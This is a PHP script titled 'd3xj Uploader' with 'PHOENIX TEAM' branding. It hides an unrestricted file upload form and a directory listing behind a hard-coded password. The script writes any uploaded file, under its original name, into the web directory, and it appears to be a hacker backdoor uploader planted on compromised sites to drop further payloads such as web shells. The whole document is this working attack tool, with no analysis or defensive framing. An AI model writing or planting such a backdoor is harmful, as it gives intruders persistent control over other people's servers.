<?php
$pass = "sad";
session_start();
?>
<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd">
<html><head><meta http-equiv="Content-Type" content="text/html; charset=windows-1256" /></head><body>
<?php
if (!empty($_GET['action']) &&  $_GET['action'] == "logout") {session_destroy();unset ($_SESSION['pass']);}

$path_name = pathinfo($_SERVER['PHP_SELF']);
$this_script = $path_name['basename'];
if (empty($_SESSION['pass'])) {$_SESSION['pass']='';}
if (empty($_POST['pass'])) {$_POST['pass']='';}
if ( $_SESSION['pass']!== $pass) 
{
    if ($_POST['pass'] == $pass) {$_SESSION['pass'] = $pass; }
    else 
    {
        echo '<center><form action="'.$_SERVER['PHP_SELF'].'" method="post"><input name="pass" type="password"><input type="submit"></form>';
        exit;
    }
}
?>
<title>d3xj Uploader</title>
<link rel='icon' type='image/gif' href='http://i.imgur.com/xEmJPDh.jpg'> 
<body style="background-color:black;"><br><br><br><br>
<link href='http://fonts.googleapis.com/css?family=Iceland' rel='stylesheet' type='text/css'>
<link href="http://fonts.googleapis.com/css?family=Quicksand" rel="stylesheet" type="text/css">
<center><font size='20' font face='Quicksand' color='green'>PHOENIX TEAM</font

<?php 

if (!empty($_FILES["file"]))
{
    if ($_FILES["file"]["error"] > 0)
       {echo "<br><br><br><font size='2' font face='Quicksand' color='red'>Error: " . $_FILES["file"]["error"] . "<br>";}
    else
       {echo "<br><br><br><font size='2' font face='Quicksand' color='green'>Filename: <font size='2' font face='Quicksand' color='red'>".$_FILES["file"]["name"]."<br/><font size='2' font face='Quicksand' color='green'>File Size: <font size='2' font face='Quicksand' color='red'>".($_FILES["file"]["size"]/1024)." kB<br/>";
       move_uploaded_file($_FILES["file"]["tmp_name"],$_FILES["file"]["name"]);
       }
}

    // open this directory 
    $myDirectory = opendir(".");
    // get each entry
    while($entryName = readdir($myDirectory)) {$dirArray[] = $entryName;} closedir($myDirectory);
    $indexCount = count($dirArray);
        echo "<center><br><font color='gray'>$indexCount files in there";
    sort($dirArray);
    echo "<center><font color='gray'><TABLE border=1 cellpadding=4 cellspacing=12 class=whitelinks><TR><TH>Filename</TH><th>Filetype</th><th>Filesize</th></TR>\n";
        for($index=0; $index < $indexCount; $index++) 
        {
            if (substr("$dirArray[$index]", 0, 1) != ".")
            {
            echo "<TR>
            <td><a href=\"$dirArray[$index]\"><font size='2' font face='Quicksand' color='green'>$dirArray[$index]</a></td>
            <td><font size='2' font face='Quicksand' color='green'>".filetype($dirArray[$index])."</td>
            <td><font size='2' font face='Quicksand' color='green'>".filesize($dirArray[$index])."</td>
                </TR>";
            }
        }
    echo "</TABLE>";
    ?>
	<form enctype="multipart/form-data" action="<?php echo $_SERVER['PHP_SELF']; ?>" method="POST"><br>
<center><input name="file" type="file" /><input type="submit" value="Upload" /></form>